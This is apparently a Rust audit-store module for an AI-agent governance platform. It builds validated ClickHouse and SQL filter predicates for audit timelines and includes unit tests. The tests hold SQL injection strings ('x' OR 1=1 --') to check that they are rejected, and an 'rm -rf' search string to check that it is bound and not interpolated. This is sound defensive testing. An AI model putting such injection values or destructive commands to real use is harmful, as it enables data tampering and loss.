#[derive(Debug, Clone, Copy, Default)]
pub struct AuditTimelineFacets<'a> {
    /// `agent_id IN (...)` (UUID-shape validated).
    pub agent_ids: &'a [String],
    /// Canonical F-14 outcome keys → `outcome IN (...)`.
    pub outcomes: &'a [String],
    /// `outcome:` search token → case-insensitive substring of `outcome`.
    pub outcome_contains: Option<&'a str>,
    /// `risk:>x` / `risk:<x` / `risk:x` bounds on `risk_score` (0..1).
    pub risk_min: Option<f64>,
    pub risk_max: Option<f64>,
    /// FacetRail risk bands (`0-25`, `25-50`, `50-75`, `75-100`, percent of
    /// `risk_score`), OR'd.
    pub risk_bands: &'a [String],
}

impl AuditTimelineFacets<'_> {
    /// In-memory form of the facet predicate (default trait impl only).
    pub fn matches(&self, e: &AuditEvent) -> bool {
        if !self.agent_ids.is_empty() && !self.agent_ids.contains(&e.agent_id) {
            return false;
        }
        if !self.outcomes.is_empty() && !self.outcomes.contains(&e.outcome) {
            return false;
        }
        if let Some(sub) = self.outcome_contains {
            if !e.outcome.to_lowercase().contains(&sub.to_lowercase()) {
                return false;
            }
        }
        let risk = f64::from(e.risk_score);
        if self.risk_min.is_some_and(|m| risk < m) || self.risk_max.is_some_and(|m| risk > m) {
            return false;
        }
        if !self.risk_bands.is_empty() {
            let in_band = self
                .risk_bands
                .iter()
                .filter_map(|b| risk_band_bounds(b))
                .any(|(lo, hi)| risk >= lo && hi.is_none_or(|h| risk < h));
            if !in_band {
                return false;
            }
        }
        true
    }
}

/// R99 — `[lo, hi)` `risk_score` bounds of a FacetRail risk band; `None`
/// for an unknown band label (rejected by [`ch_timeline_facet_conditions`]).
fn risk_band_bounds(band: &str) -> Option<(f64, Option<f64>)> {
    match band {
        "0-25" => Some((0.0, Some(0.25))),
        "25-50" => Some((0.25, Some(0.5))),
        "50-75" => Some((0.5, Some(0.75))),
        "75-100" => Some((0.75, None)),
        _ => None,
    }
}

/// R99 — one bucket of [`AuditStore::query_timeline_refined`]. Same fields as
/// [`TimelineBucket`] plus `flagged` (canonical `outcome = 'filtered'`, the
/// pressure map's "flag" stack — matches the console's `isFilteredOutcome`).
#[derive(Debug, Clone, PartialEq)]
pub struct RefinedTimelineBucket {
    pub bucket: String,
    pub events: i64,
    pub avg_risk: f64,
    pub denies: i64,
    pub flagged: i64,
    pub data_redacted: i64,
}

fn uuid_shape(s: &str) -> bool {
    s.chars().all(|c| c.is_ascii_hexdigit() || c == '-')
}

/// R99 — the ClickHouse `WHERE` predicates for an [`AuditRefinedFilter`],
/// in the exact order `count_refined` has always emitted them: scalar
/// filters, then one `dim_<key> = ?` per entry of `dim_keys` (caller passes
/// them sorted and has ensured the columns exist), then the U2 refinements.
/// Returns the predicates and the free-text value to bind AFTER the dim
/// values. Every interpolated value passes the same UUID-shape /
/// `ch_string_safe` / `VALID_EVENT_TYPES` guards the store always used (the
/// driver does not parameterize these predicates).
pub(crate) fn ch_refined_conditions(
    f: &AuditRefinedFilter<'_>,
    dim_keys: &[&String],
) -> Result<(Vec<String>, Option<String>), AgentumError> {
    let mut conditions: Vec<String> = Vec::new();
    if let Some(tid) = f.tenant_id {
        if !uuid_shape(tid) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tenant_id format: {tid}"
            )));
        }
        conditions.push(format!("tenant_id = '{tid}'"));
    }
    if let Some(aid) = f.agent_id {
        if !uuid_shape(aid) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid agent_id format: {aid}"
            )));
        }
        conditions.push(format!("agent_id = '{aid}'"));
    }
    if let Some(et) = f.event_type {
        if !VALID_EVENT_TYPES.contains(&et) {
            return Err(AgentumError::AuditQuery(format!(
                "unknown event_type: {et}"
            )));
        }
        conditions.push(format!("event_type = '{et}'"));
    }
    if !f.event_types.is_empty() {
        let mut quoted: Vec<String> = Vec::with_capacity(f.event_types.len());
        for et in f.event_types {
            if !VALID_EVENT_TYPES.contains(&et.as_str()) {
                return Err(AgentumError::AuditQuery(format!(
                    "unknown event_type: {et}"
                )));
            }
            if !ch_string_safe(et) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid event_type format: {et}"
                )));
            }
            quoted.push(format!("'{et}'"));
        }
        conditions.push(format!("event_type IN ({})", quoted.join(",")));
    }
    if let Some(from) = f.from {
        conditions.push(format!("ts >= toDateTime({})", from.timestamp()));
    }
    if let Some(to) = f.to {
        conditions.push(format!("ts <= toDateTime({})", to.timestamp()));
    }
    for (col, val) in [
        ("user_email", f.user_email),
        ("user_trust", f.user_trust),
        ("resource_id", f.resource_id),
    ] {
        if let Some(v) = val {
            if !ch_string_safe(v) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid {col} format: {v}"
                )));
            }
            conditions.push(format!("{col} = '{v}'"));
        }
    }
    // `%` selects LIKE vs exact match.
    if let Some(t) = f.tool {
        if !ch_string_safe(t) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid tool format: {t}"
            )));
        }
        if t.contains('%') {
            conditions.push(format!("tool LIKE '{t}'"));
        } else {
            conditions.push(format!("tool = '{t}'"));
        }
    }
    if !f.tool_patterns.is_empty() {
        let mut ors: Vec<String> = Vec::with_capacity(f.tool_patterns.len());
        for p in f.tool_patterns {
            if !ch_string_safe(p) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid tool pattern: {p}"
                )));
            }
            ors.push(format!("tool LIKE '{p}'"));
        }
        conditions.push(format!("({})", ors.join(" OR ")));
    }
    if let Some(ws) = f.workspace_id {
        if !uuid_shape(ws) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid workspace_id format: {ws}"
            )));
        }
        conditions.push(format!("workspace_id = '{ws}'"));
    }
    if let Some(prj) = f.project_id {
        if !uuid_shape(prj) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid project_id format: {prj}"
            )));
        }
        conditions.push(format!("project_id = '{prj}'"));
    }
    // Operator scope predicate: empty slice → no narrowing; non-empty →
    // `project_id IN (...)`, UUID-shape validated. Mirrors the handler-level
    // `apply_scope_filter` so a count can never exceed the visible rows.
    if !f.allowed_projects.is_empty() {
        let mut quoted: Vec<String> = Vec::with_capacity(f.allowed_projects.len());
        for prj in f.allowed_projects {
            if !uuid_shape(prj) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid allowed_projects entry: {prj}"
                )));
            }
            quoted.push(format!("'{prj}'"));
        }
        conditions.push(format!("project_id IN ({})", quoted.join(",")));
    }
    // LOG-R1c facets + SUC-UI-1a pivots.
    for (col, val) in [
        ("decision_source", f.decision_source),
        ("turn_id", f.turn_id),
        ("agent_user_id", f.agent_user_id),
        ("session_id", f.session_id),
        ("mcp_server_id", f.mcp_server_id),
        ("user_tier", f.user_tier),
    ] {
        if let Some(v) = val {
            if !ch_string_safe(v) {
                return Err(AgentumError::AuditQuery(format!("invalid {col}: {v}")));
            }
            conditions.push(format!("{col} = '{v}'"));
        }
    }
    // V01a — dim pushdown (values bound by the caller, in this order).
    for key in dim_keys {
        conditions.push(format!("dim_{key} = ?"));
    }
    // U2 — operator-feed refinements (free-text bind follows the dims).
    let mut text = None;
    if let Some(refine) = f.refine {
        let (refine_conds, refine_text) = ch_feed_refine_conditions(refine)?;
        conditions.extend(refine_conds);
        text = refine_text;
    }
    Ok((conditions, text))
}

/// R99 — ClickHouse predicates for [`AuditTimelineFacets`]. Constant
/// literals and validated values only (no binds).
pub(crate) fn ch_timeline_facet_conditions(
    facets: &AuditTimelineFacets<'_>,
) -> Result<Vec<String>, AgentumError> {
    let mut conds = Vec::new();
    if !facets.agent_ids.is_empty() {
        let mut quoted = Vec::with_capacity(facets.agent_ids.len());
        for a in facets.agent_ids {
            if a.is_empty() || !uuid_shape(a) {
                return Err(AgentumError::AuditQuery(format!(
                    "invalid agent_id format: {a}"
                )));
            }
            quoted.push(format!("'{a}'"));
        }
        conds.push(format!("agent_id IN ({})", quoted.join(",")));
    }
    if !facets.outcomes.is_empty() {
        let mut quoted = Vec::with_capacity(facets.outcomes.len());
        for o in facets.outcomes {
            if o.is_empty() || !ch_string_safe(o) {
                return Err(AgentumError::AuditQuery(format!("invalid outcome: {o}")));
            }
            quoted.push(format!("'{o}'"));
        }
        conds.push(format!("outcome IN ({})", quoted.join(",")));
    }
    if let Some(sub) = facets.outcome_contains {
        if sub.is_empty() || !ch_string_safe(sub) {
            return Err(AgentumError::AuditQuery(format!("invalid outcome: {sub}")));
        }
        conds.push(format!("positionCaseInsensitiveUTF8(outcome, '{sub}') > 0"));
    }
    for (op, val) in [(">=", facets.risk_min), ("<=", facets.risk_max)] {
        if let Some(v) = val {
            if !v.is_finite() {
                return Err(AgentumError::AuditQuery("invalid risk bound".to_string()));
            }
            conds.push(format!("risk_score {op} {v}"));
        }
    }
    if !facets.risk_bands.is_empty() {
        let mut ors = Vec::with_capacity(facets.risk_bands.len());
        for b in facets.risk_bands {
            let (lo, hi) = risk_band_bounds(b)
                .ok_or_else(|| AgentumError::AuditQuery(format!("invalid risk band: {b}")))?;
            ors.push(match hi {
                Some(h) => format!("(risk_score >= {lo} AND risk_score < {h})"),
                None => format!("risk_score >= {lo}"),
            });
        }
        conds.push(format!("({})", ors.join(" OR ")));
    }
    Ok(conds)
}

/// R99 — the refined timeline aggregate SQL. `where_conds` must be non-empty
/// (the caller always carries the tenant predicate). Bucket labels use the
/// same `formatDateTime` shape as [`AuditStore::query_timeline`] (`%i` is the
/// minute token — `%M` is the month name in ClickHouse, P4-A1).
pub(crate) fn ch_timeline_refined_sql(
    where_conds: &[String],
    bucket: TimelineBucketWidth,
    settings: &str,
) -> String {
    let trunc = match bucket {
        TimelineBucketWidth::Hour => "toStartOfHour(ts)",
        TimelineBucketWidth::Day => "toStartOfDay(ts)",
        TimelineBucketWidth::Week => "toDateTime(toStartOfWeek(ts, 1))",
    };
    format!(
        "SELECT formatDateTime({trunc}, '%Y-%m-%d %H:%i:%S') AS bucket, \
         toInt64(count(*)) AS events, \
         toFloat64(COALESCE(avg(risk_score), 0.0)) AS avg_risk, \
         toInt64(countIf(outcome = 'blocked')) AS denies, \
         toInt64(countIf(outcome = 'filtered')) AS flagged, \
         toInt64(countIf(event_type = 'data_redacted')) AS data_redacted \
         FROM audit_events \
         WHERE {} \
         GROUP BY bucket ORDER BY bucket ASC LIMIT 720{settings}",
        where_conds.join(" AND ")
    )
}

/// R99 — truncate `ts` to its bucket label (in-memory default impl).
fn timeline_bucket_label(ts: DateTime<Utc>, bucket: TimelineBucketWidth) -> String {
    use chrono::{Datelike, Timelike};
    let hour = ts
        .with_minute(0)
        .and_then(|t| t.with_second(0))
        .and_then(|t| t.with_nanosecond(0))
        .unwrap_or(ts);
    let truncated = match bucket {
        TimelineBucketWidth::Hour => hour,
        TimelineBucketWidth::Day => hour.with_hour(0).unwrap_or(hour),
        TimelineBucketWidth::Week => {
            let day = hour.with_hour(0).unwrap_or(hour);
            day - chrono::Duration::days(i64::from(day.weekday().num_days_from_monday()))
        }
    };
    truncated.format("%Y-%m-%d %H:%M:%S").to_string()
}

/// R99 — fold events into [`RefinedTimelineBucket`]s (default trait impl).
fn fold_refined_timeline<'e>(
    events: impl Iterator<Item = &'e AuditEvent>,
    bucket: TimelineBucketWidth,
) -> Vec<RefinedTimelineBucket> {
    // (events, risk_sum, denies, flagged, data_redacted)
    let mut map: std::collections::BTreeMap<String, (i64, f64, i64, i64, i64)> =
        std::collections::BTreeMap::new();
    for e in events {
        let entry = map
            .entry(timeline_bucket_label(e.ts, bucket))
            .or_insert((0, 0.0, 0, 0, 0));
        entry.0 += 1;
        entry.1 += f64::from(e.risk_score);
        if e.outcome == "blocked" {
            entry.2 += 1;
        }
        if e.outcome == "filtered" {
            entry.3 += 1;
        }
        if e.event_type == agentum_core::models::audit::AuditEventType::DataRedacted {
            entry.4 += 1;
        }
    }
    map.into_iter()
        .take(720)
        .map(
            |(bucket, (events, risk_sum, denies, flagged, data_redacted))| RefinedTimelineBucket {
                bucket,
                events,
                avg_risk: if events > 0 {
                    risk_sum / events as f64
                } else {
                    0.0
                },
                denies,
                flagged,
                data_redacted,
            },
        )
        .collect()
}

#[cfg(test)]
mod r99_refined_timeline_tests {
    use super::*;

    const T: &str = "11111111-1111-1111-1111-111111111111";
    const W: &str = "22222222-2222-2222-2222-222222222222";
    const P: &str = "33333333-3333-3333-3333-333333333333";
    const A: &str = "44444444-4444-4444-4444-444444444444";

    fn base<'a>() -> AuditRefinedFilter<'a> {
        AuditRefinedFilter {
            tenant_id: Some(T),
            workspace_id: Some(W),
            project_id: Some(P),
            ..Default::default()
        }
    }

    #[test]
    fn tenant_and_project_scope_are_always_first_predicates() {
        let (conds, text) = ch_refined_conditions(&base(), &[]).expect("conds");
        assert_eq!(conds[0], format!("tenant_id = '{T}'"));
        assert!(conds.contains(&format!("workspace_id = '{W}'")));
        assert!(conds.contains(&format!("project_id = '{P}'")));
        assert!(text.is_none());
    }

    #[test]
    fn allowed_projects_narrow_with_in_list_and_reject_injection() {
        let allowed = vec![P.to_string()];
        let f = AuditRefinedFilter {
            allowed_projects: &allowed,
            ..base()
        };
        let (conds, _) = ch_refined_conditions(&f, &[]).expect("conds");
        assert!(conds.contains(&format!("project_id IN ('{P}')")));

        let bad = vec!["x' OR 1=1 --".to_string()];
        let f = AuditRefinedFilter {
            allowed_projects: &bad,
            ..base()
        };
        assert!(ch_refined_conditions(&f, &[]).is_err());
        let f = AuditRefinedFilter {
            tenant_id: Some("t' OR '1'='1"),
            ..base()
        };
        assert!(ch_refined_conditions(&f, &[]).is_err());
    }

    #[test]
    fn free_text_is_bound_after_dims_and_simulations_hidden() {
        let refine = AuditFeedRefine {
            hide_simulations: true,
            text: Some("rm -rf".to_string()),
        };
        let k = "account_id".to_string();
        let f = AuditRefinedFilter {
            refine: Some(&refine),
            ..base()
        };
        let (conds, text) = ch_refined_conditions(&f, &[&k]).expect("conds");
        let dim_pos = conds
            .iter()
            .position(|c| c == "dim_account_id = ?")
            .expect("dim");
        let text_pos = conds
            .iter()
            .position(|c| c.starts_with("positionCaseInsensitiveUTF8(concat("))
            .expect("text predicate");
        assert!(dim_pos < text_pos, "dim bind must precede the text bind");
        assert!(conds.iter().any(|c| c.contains("policy_simulated")));
        // The search text is a bind value, never interpolated.
        assert_eq!(text.as_deref(), Some("rm -rf"));
        assert!(!conds.iter().any(|c| c.contains("rm -rf")));
    }

    #[test]
    fn list_facets_render_as_equality_predicates() {
        let f = AuditRefinedFilter {
            agent_id: Some(A),
            event_type: Some("policy_deny"),
            decision_source: Some("proxy"),
            session_id: Some("sess-1"),
            ..base()
        };
        let (conds, _) = ch_refined_conditions(&f, &[]).expect("conds");
        assert!(conds.contains(&format!("agent_id = '{A}'")));
        assert!(conds.contains(&"event_type = 'policy_deny'".to_string()));
        assert!(conds.contains(&"decision_source = 'proxy'".to_string()));
        assert!(conds.contains(&"session_id = 'sess-1'".to_string()));
        let f = AuditRefinedFilter {
            event_type: Some("not_a_type"),
            ..base()
        };
        assert!(ch_refined_conditions(&f, &[]).is_err());
    }

    #[test]
    fn timeline_facets_build_bounded_predicates() {
        let agents = vec![A.to_string()];
        let outcomes = vec!["blocked".to_string(), "filtered".to_string()];
        let bands = vec!["0-25".to_string(), "75-100".to_string()];
        let facets = AuditTimelineFacets {
            agent_ids: &agents,
            outcomes: &outcomes,
            outcome_contains: Some("block"),
            risk_min: Some(0.6),
            risk_max: None,
            risk_bands: &bands,
        };
        let conds = ch_timeline_facet_conditions(&facets).expect("facets");
        assert!(conds.contains(&format!("agent_id IN ('{A}')")));
        assert!(conds.contains(&"outcome IN ('blocked','filtered')".to_string()));
        assert!(conds.contains(&"positionCaseInsensitiveUTF8(outcome, 'block') > 0".to_string()));
        assert!(conds.contains(&"risk_score >= 0.6".to_string()));
        assert!(conds.contains(
            &"((risk_score >= 0 AND risk_score < 0.25) OR risk_score >= 0.75)".to_string()
        ));

        let bad_band = vec!["0-100".to_string()];
        let f = AuditTimelineFacets {
            risk_bands: &bad_band,
            ..Default::default()
        };
        assert!(ch_timeline_facet_conditions(&f).is_err());
        let f = AuditTimelineFacets {
            outcome_contains: Some("x'"),
            ..Default::default()
        };
        assert!(ch_timeline_facet_conditions(&f).is_err());
        let f = AuditTimelineFacets {
            risk_min: Some(f64::NAN),
            ..Default::default()
        };
        assert!(ch_timeline_facet_conditions(&f).is_err());
    }

    #[test]
    fn timeline_sql_aggregates_in_clickhouse_without_fetching_rows() {
        let sql = ch_timeline_refined_sql(
            &[format!("tenant_id = '{T}'"), format!("project_id = '{P}'")],
            TimelineBucketWidth::Hour,
            " SETTINGS max_execution_time = 15",
        );
        assert!(sql.starts_with("SELECT formatDateTime(toStartOfHour(ts), '%Y-%m-%d %H:%i:%S')"));
        assert!(sql.contains("countIf(outcome = 'blocked')) AS denies"));
        assert!(sql.contains("countIf(outcome = 'filtered')) AS flagged"));
        assert!(sql.contains(&format!("WHERE tenant_id = '{T}' AND project_id = '{P}'")));
        assert!(sql.contains("GROUP BY bucket ORDER BY bucket ASC LIMIT 720 SETTINGS"));
        assert!(!sql.contains("SELECT *"));
    }

    fn ev(ts: &str, outcome: &str, risk: f32, agent: &str) -> AuditEvent {
        AuditEvent {
            ts: DateTime::parse_from_rfc3339(ts)
                .expect("ts")
                .with_timezone(&Utc),
            outcome: outcome.to_string(),
            risk_score: risk,
            agent_id: agent.to_string(),
            project_id: Some(P.to_string()),
            ..Default::default()
        }
    }

    #[test]
    fn in_memory_fold_buckets_and_counts_denies_and_flags() {
        let events = [
            ev("2026-10-10T10:05:00Z", "blocked", 0.9, A),
            ev("2026-10-10T10:55:00Z", "filtered", 0.5, A),
            ev("2026-10-10T11:01:00Z", "allowed", 0.1, A),
        ];
        let out = fold_refined_timeline(events.iter(), TimelineBucketWidth::Hour);
        assert_eq!(out.len(), 2);
        assert_eq!(out[0].bucket, "2026-10-10 10:00:00");
        assert_eq!((out[0].events, out[0].denies, out[0].flagged), (2, 1, 1));
        assert!((out[0].avg_risk - 0.7).abs() < 1e-6);
        assert_eq!(out[1].bucket, "2026-10-10 11:00:00");
        // 2026-10-10 is a Saturday → week bucket starts Monday 10-05.
        let week = fold_refined_timeline(events.iter(), TimelineBucketWidth::Week);
        assert_eq!(week[0].bucket, "2026-10-05 00:00:00");
    }

    #[test]
    fn in_memory_facets_match_like_the_sql() {
        let outcomes = vec!["blocked".to_string()];
        let bands = vec!["75-100".to_string()];
        let facets = AuditTimelineFacets {
            outcomes: &outcomes,
            risk_bands: &bands,
            ..Default::default()
        };
        assert!(facets.matches(&ev("2026-10-10T10:05:00Z", "blocked", 0.9, A)));
        assert!(!facets.matches(&ev("2026-10-10T10:05:00Z", "blocked", 0.2, A)));
        assert!(!facets.matches(&ev("2026-10-10T10:05:00Z", "allowed", 0.9, A)));
    }
}

/// U2 — Postgres/SQLite predicates for an [`AuditFeedRefine`]. Advances
/// `param_idx` past the free-text placeholder; the returned value is the
/// escaped `LIKE` pattern to bind there.
fn sql_feed_refine_conditions(
    refine: &AuditFeedRefine,
    param_idx: &mut usize,
) -> Result<(Vec<String>, Option<String>), AgentumError> {
    refine.validate()?;
    let mut conds = Vec::new();
    if refine.hide_simulations {
        conds.push(format!(
            "NOT (COALESCE(event_type,'') = '{POLICY_SIMULATED_EVENT_TYPE}' \
             OR COALESCE(tool,'') = '{SIMULATE_SHELL_AUDIT_TOOL}')"
        ));
    }
    let mut pattern = None;
    if let Some(t) = &refine.text {
        let escaped = t
            .to_lowercase()
            .replace('\\', "\\\\")
            .replace('%', "\\%")
            .replace('_', "\\_");
        conds.push(format!(
            "LOWER(COALESCE(event_type,'') || ' ' || COALESCE(tool,'') || ' ' || \
             COALESCE(resource,'') || ' ' || COALESCE(outcome,'') || ' ' || \
             COALESCE(actor,'') || ' ' || COALESCE(agent_id,'') || ' ' || \
             COALESCE(user_email,'') || ' ' || COALESCE(detail,'')) LIKE ${} ESCAPE '\\'",
            *param_idx
        ));
        *param_idx += 1;
        pattern = Some(format!("%{escaped}%"));
    }
    Ok((conds, pattern))
}

/// Returns `true` if `s` is safe to interpolate into a ClickHouse SQL string
/// literal (single-quoted `'...'`). Rejects:
/// - `'` — breaks out of the string literal in all ClickHouse configurations
/// - `\` — breaks out if `allow_backslash_escapes=1` is set on the server
///   (non-default, but some deployments enable it for MySQL compatibility)
///
/// ClickHouse has no other escape mechanism usable from within a string context
/// (no format strings, no stored procedures, no `"` quoting) — this function is
/// the complete guard for string-interpolated query parameters. Prefer positional
/// `?` binding (via `.bind(value)`) for single-value predicates where possible.
fn ch_string_safe(s: &str) -> bool {
    !s.contains('\'') && !s.contains('\\')
}

/// M3/G14 — defence-in-depth check that a `dim_*` column name interpolated
/// into an audit query is a legal internal identifier. Callers are expected to
/// build `dim_<sanitized>` names, but the store re-validates the shape
/// (`^[a-z][a-z0-9_]{0,63}$`) so a malformed name can never reach SQL. This
/// covers the fixed `dim_derived_customer` / `dim_customer_id` names and every
/// materialised `dim_<primary_key>` column.
fn ch_column_safe(s: &str) -> bool {
    let mut chars = s.chars();
    match chars.next() {
        Some(c) if c.is_ascii_lowercase() => {}
        _ => return false,
    }
    s.len() <= 64 && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
}

/// Hard cap on the number of `?dim[<key>]=<value>` filters a single
/// audit query may carry. Bounds the SQL build size and the per-request
/// column-existence probe count so a hostile client cannot inflate the
/// WHERE clause via `?dim[a]=1&dim[b]=2&...&dim[zzz]=N`.
///
/// Operators in practice filter by 1–3 dims (account_id, user_class,
/// maybe a per-customer plan tier). Ten leaves comfortable headroom.
/// Surfaced via [`AgentumError::DimensionLimitExceeded`] which the API
/// layer maps to HTTP 400.
pub const MAX_DIM_FILTERS: usize = 10;

/// Validate a dimension name supplied via `?dim[<key>]=<value>` for an
/// audit query. Matches the same regex
/// (`^[a-z][a-z0-9_]{0,31}$`) `agentum-identity-schema`'s
/// `rule_2_dimension_names` enforces at schema-install time, so any name
/// reaching the store is shaped like a legal dimension and the
/// `dim_<key>` column-name interpolation is safe.
///
/// We inline the regex rather than re-exporting from
/// `agentum-identity-schema` to keep the audit-query path free of a
/// cross-crate constraint dance — both sides own the same shape and the
/// regex is one line.
fn validate_dim_key(key: &str) -> Result<(), AgentumError> {
    static RE: OnceLock<Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        // Identical to `agentum-identity-schema::dimension_name_regex`.
        // Literal regex; verified by the unit tests below.
        #[allow(clippy::expect_used)]
        Regex::new(r"^[a-z][a-z0-9_]{0,31}$").expect("static dim-key regex must compile")
    });
    if !re.is_match(key) {
        return Err(AgentumError::UnknownDimension(key.to_string()));
    }
    Ok(())
}

/// Cap-check + key-validate a dim filter map. Centralised so both the
/// `query` and `count` ClickHouse impls (and any future SQL backend)
/// fail with identical error shapes.
fn validate_dim_filters(dim: &HashMap<String, String>) -> Result<(), AgentumError> {
    if dim.len() > MAX_DIM_FILTERS {
        return Err(AgentumError::DimensionLimitExceeded {
            limit: MAX_DIM_FILTERS,
            got: dim.len(),
        });
    }
    for (key, value) in dim {
        validate_dim_key(key)?;
        // Defence-in-depth even though values are bound, not interpolated:
        // if a future backend reaches for string interpolation for a
        // perf reason, the `'`/`\` guard already fired.
        if !ch_string_safe(value) {
            return Err(AgentumError::AuditQuery(format!(
                "invalid dim value for {key}"
            )));
        }
    }
    Ok(())
}

/// Process-local cache of `dim_<key>` column names known to exist on the
/// ClickHouse `audit_events` table.
///
/// The set is purely a positive cache: insertion happens only after a
/// successful `system.columns` probe that returned a non-empty
/// `column_type`. Negative results are NOT cached — a missing
/// `dim_account_id` today may exist tomorrow after a `schema apply` lands,
/// and the audit query path must surface the existence on the next call
/// without waiting for a process restart.
///
/// Bounded growth: callers only insert keys that have already passed
/// [`validate_dim_key`] (shape `^[a-z][a-z0-9_]{0,31}$`). A tenant cannot
/// inflate this set beyond the dimension union of every active
/// `agent_schema`, which is in turn capped by the materialised-column
/// budget. No eviction needed.
static KNOWN_DIM_COLUMNS: once_cell::sync::Lazy<dashmap::DashSet<String>> =
    once_cell::sync::Lazy::new(dashmap::DashSet::new);

/// Test-only reset — empties the dim column cache so tests don't
/// interfere with each other through this process-global state.
/// Currently unused (the V01a tests exercise the cap / shape / DbAuditStore
/// paths which never touch this cache); kept so a future
/// `ClickHouseAuditStore`-backed integration test can isolate from
/// peers without restarting the process.
#[cfg(test)]
#[allow(dead_code)]
pub(crate) fn reset_known_dim_columns() {
    KNOWN_DIM_COLUMNS.clear();
}

/// Phase 4.5 Task 4.5.1 — parse a borrowed `event_id_in` slice into a
/// pre-validated `Vec<Uuid>`. Empty / absent slice returns an empty
/// vec (no predicate). Each non-empty entry must parse as a UUID;
/// malformed entries surface as `AgentumError::AuditQuery` so the
/// caller can 400 the request cleanly.
///
/// Extracted as a free function so the helper is unit-testable without
/// touching ClickHouse or a live store.
fn parse_event_id_in(raw: Option<&[String]>) -> Result<Vec<uuid::Uuid>, AgentumError> {
    let Some(slice) = raw else {
        return Ok(Vec::new());
    };
    let mut out = Vec::with_capacity(slice.len());
    for s in slice.iter().filter(|s| !s.is_empty()) {
        let parsed = uuid::Uuid::parse_str(s)
            .map_err(|_| AgentumError::AuditQuery(format!("invalid event_id format: {s}")))?;
        out.push(parsed);
    }
    Ok(out)
}

/// Phase 4.5 Task 4.5.1 — emit the `event_id IN (toUUID(...), …)`
/// clause for the activity query. Returns `None` when the input is
/// empty (the caller omits the predicate entirely).
fn build_event_id_in_clause(ids: &[uuid::Uuid]) -> Option<String> {
    if ids.is_empty() {
        return None;
    }
    let lits: Vec<String> = ids.iter().map(|u| format!("toUUID('{u}')")).collect();
    Some(format!("event_id IN ({})", lits.join(", ")))
}

/// S1-11a — input to [`ClickHouseAuditStore::probe_dropped_dims_have_data`].
///
/// Pairs the logical dim name (used as the `dim_overflow` map key) with
/// an optional ClickHouse column (set only when the dim was materialized
/// in the previous schema). Callers populate `column` from
/// `Dimension::clickhouse.column` and leave it `None` for dims that lived
/// only in `dim_overflow`. The probe checks BOTH locations and returns
/// hits keyed by `logical_name` so the operator-facing
/// `AgentumError::DataLossNotAllowed { dim, .. }` carries the dimension
/// name an operator recognises.
#[derive(Debug, Clone)]
pub struct DroppedDim {
    /// `dimensions[].name` from the schema — the `dim_overflow` map key.
    /// MUST match the regex `^[a-z][a-z0-9_]{0,31}$` (enforced
    /// at parse time, so any name reaching this probe is safe).
    pub logical_name: String,
    /// ClickHouse column name (e.g. `dim_account_id`) when the dim was
    /// materialized in the previous schema. `None` for overflow-only
    /// dims, in which case the probe checks only `dim_overflow`.
    pub column: Option<String>,
}

/// ClickHouse-backed audit store. Used in multi-node production deployments.
pub struct ClickHouseAuditStore {
    client: clickhouse::Client,
    /// Active database name — used by the codec-conflict probe at
    /// `system.columns`. Kept verbatim from the `new` arg so the
    /// probe issues `WHERE database = ?` against the same DB the client
    /// is bound to.
    database: String,
    /// Tenant-schema source for `apply_all_agent_schemas`.
    /// Wrapped in `Arc` because the same handle lives on `AppState`
    /// alongside other consumers; this store just borrows a clone.
    tenant_schema_store: Arc<PgAgentSchemaStore>,
    /// Server-side `agent_id → (workspace_id, project_id, ...)`
    /// resolver. `write_batch` and `insert_endpoint_batch` pre-resolve
    /// every unique `agent_id` in a batch before the SQL build phase to
    /// populate the new scope columns without an N-row Postgres
    /// round-trip. The resolver maintains its own moka cache (5 min TTL);
    /// `None` returns are normal (un-onboarded
    /// agents) and surface as NULL columns on the row.
    agent_resolver: Arc<AgentResolver>,
    /// Endpoint-plane `device_id → ProjectScope` resolver.
    /// `insert_endpoint_batch` queries this resolver FIRST (preferring
    /// the device-keyed lookup, the authoritative source for the
    /// endpoint plane) and only falls back to `agent_resolver` when the
    /// device row hasn't been seen yet (post-enrol cache-warm gap or
    /// in-flight events). `None` returns are normal
    /// (un-onboarded devices) and surface as NULL columns on the row.
    device_resolver: Arc<DeviceResolver>,
    /// `usage_events` emitter for the `audit.event` emission.
    /// `write_batch` coalesces by `(tenant_id,
    /// workspace_id, project_id)` and fires one `emit_best_effort` per
    /// scope tuple AFTER the ClickHouse insert succeeds. Endpoint
    /// binaries pass `Arc::new(UsageEmitter::disabled())` — billing is
    /// API-plane only at v1.
    usage_emitter: Arc<UsageEmitter>,
    /// `tenant_id → tier` resolver. Used by `write_batch` to stamp
    /// `tenant_tier` on every row so the per-tier ClickHouse TTL (TB1)
    /// fires correctly for free/starter tenants. Mirrors the
    /// `agent_resolver` field but keyed on tenant, not agent. Endpoint
    /// rows go to `endpoint_audit_events` (separate writer) so they do
    /// not consult this resolver.
    tier_resolver: Arc<agentum_core::tenant_tier_resolver::TenantTierResolver>,
}

impl ClickHouseAuditStore {
    pub fn new(
        url: &str,
        database: &str,
        tenant_schema_store: Arc<PgAgentSchemaStore>,
        agent_resolver: Arc<AgentResolver>,
        device_resolver: Arc<DeviceResolver>,
        usage_emitter: Arc<UsageEmitter>,
        tier_resolver: Arc<agentum_core::tenant_tier_resolver::TenantTierResolver>,
    ) -> Self {
        // The clickhouse crate's with_url() does NOT parse embedded credentials
        // (http://user:pass@host). Parse them explicitly and strip from the base URL.
        let (base_url, user, password) = Self::parse_url_credentials(url);
        let mut client = clickhouse::Client::default()
            .with_url(&base_url)
            .with_database(database)
            // Server-side async inserts: ClickHouse buffers rows for up to 200ms
            // before flushing to disk, so insert.end().await returns after the
            // server acknowledges durability (~2-5ms) instead of waiting for a
            // full MergeTree flush (~5-20ms). wait_for_async_insert=1 means we
            // block until ClickHouse confirms the rows are in its buffer and will
            // survive a server restart — critical for audit durability.
            // async_insert_deduplicate=1 makes ClickHouse idempotent on retries:
            // if the DLQ re-submits a batch that was already buffered, duplicate
            // rows are silently dropped within the async insert window.
            .with_compression(clickhouse::Compression::Lz4)
            .with_option("async_insert", "1")
